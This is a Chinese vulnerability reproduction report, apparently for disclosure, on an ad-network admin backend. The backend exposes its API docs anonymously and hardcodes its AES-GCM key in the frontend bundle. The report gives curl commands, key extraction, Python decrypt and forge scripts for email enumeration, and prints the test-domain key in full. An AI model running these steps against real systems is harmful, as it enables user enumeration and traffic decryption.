## 漏洞本质
T1 广告联盟测试管理后台（Xcdn 前置）把 SpringDoc(OpenAPI 3.1.0) 接口文档匿名暴露在公网，且 API 请求/响应统一加密所用 AES-256-GCM 密钥硬编码在公开前端 bundle。加密层仅防爬/防分析，不构成鉴权：任何访问者提取密钥后即可离线解密全部报文，并按同协议构造"合法"加密请求匿名调用登录前接口（如 `/v1/user/checkEmail` 做邮箱存在性枚举），`/api/actuator/health` 亦匿名泄露微服务拓扑（ad-bff/redis/discovery）。

## 前置条件
1. 目标可出网访问（CDN 边缘即可，无需源站 IP）。
2. 本机 python3 + pycryptodome（离线解密/构造报文）。
3. 无需任何账号/Token/Cookie，全流程匿名可复现。
4. 若本地代理改写回包导致误判，curl 加 `-sk` 或 `--noproxy '*'`。

## 复现步骤

### ① 匿名读 SpringDoc 接口文档
```bash
curl -sk https://TARGET/api/admin-api/system/v3/api-docs -o system.json
curl -sk https://TARGET/api/admin-api/auth/v3/api-docs -o auth.json
```
判据：HTTP 200。system.json ≈62364B、55 paths，含 `/common/uploadFile`、`/user/modifyPassword`、`/userBalance/freeze`、`/materialLibrary/deleteMaterialLibrary/{id}`；auth.json 8 接口，含 `/v1/user/login`、`/v1/user/checkEmail`、`/sso/login`、`/sso/metrics`。

### ② 提取前端硬编码 AES-256-GCM 密钥
```bash
curl -sk https://TARGET/app.config.js -o app.config.js          # 拿前端入口
curl -sk https://TARGET/assets/index-<hash>.js -o index.js      # 用 HTML 引用里的最新 bundle 名
grep -oE 'Uint8Array.from\(\[[0-9, ]+\]\)' index.js
```
把字节数组还原为 32 字节 hex（测试域 `aa2ff4b85078b48e02f1b33c65dd04f19dcfc686a935e81ba03634dec1db0c33`；生产域密钥 `d406af...` 不同，别混用）。协议：AES-256-GCM，nonce=密文前 12 字节，无 AAD，输出 base64(nonce||ct||tag)。

### ③ 离线解密验证密钥有效性
```python
from Crypto.Cipher import AES
import base64
KEY = bytes.fromhex("aa2ff4b85078b48e02f1b33c65dd04f19dcfc686a935e81ba03634dec1db0c33")
raw = base64.b64decode(body.strip('"'))
c = AES.new(KEY, AES.MODE_GCM, nonce=raw[:12])
print(c.decrypt_and_verify(raw[12:-16], raw[-16:]).decode())
```
判据：解密某加密响应得 `{"code":10,"msg":"login.token.invalid"}`（GCM tag 通过 = 密钥正确）。

### ④ 匿名构造加密请求做用户枚举（登录前接口）
```python
from Crypto.Cipher import AES
import base64, os, json
KEY = bytes.fromhex("aa2ff4b85078b48e02f1b33c65dd04f19dcfc686a935e81ba03634dec1db0c33")
def enc(o):
    nonce = os.urandom(12)
    c = AES.new(KEY, AES.MODE_GCM, nonce=nonce)
    ct, tag = c.encrypt_and_digest(json.dumps(o).encode())
    return base64.b64encode(nonce+ct+tag).decode()
print(enc({"loginEmail":"<目标邮箱>"}))
```
```bash
curl -sk -X POST https://TARGET/api/admin-api/auth/v1/user/checkEmail \
  -H 'Content-Type: application/json' --data '<上一步输出的 base64>'
```
判据：HTTP 200 `{"code":0,"msg":"操作成功","data":{"isExists":false/true}}`（无 token 即返回存在性，可批量枚举邮箱）。反向证伪：发未加密 JSON body → 返回明文 `DECRYPT_FAIL`，证明服务端统一解密层用的正是该密钥。

### ⑤ 匿名读健康面（微服务拓扑）
```bash
curl -sk https://TARGET/api/actuator/health
```
判据：HTTP 200 `{"code":0,"data":{"service":"ad-bff","discovery":"UP","redis":"UP","status":"UP"}}`。

## 失败常见原因
1. api-docs 路径前缀不统一：先拉 `/api/v3/api-docs/swagger-config` 或 `/api/doc.html` 拿实际 urls[]，别硬套 `/api/admin-api/{service}/v3/api-docs`。
2. bundle 名带构建 hash（index-*.js），先读 HTML 里的引用定位最新 bundle 再 grep，否则密钥提取不到。
3. 解密报 MAC check failed：body 去掉外层引号；确认 nonce 取前 12 字节、tag 取末 16 字节、无 AAD。
4. 测试域/生产域密钥不同（测试 `aa2ff4b8...`、生产 `d406af...`），拿到哪个域就用哪个域的密钥，别混用。
5. 走了本地代理被改写回包导致误判 → 加 `-sk` 或 `--noproxy '*'`。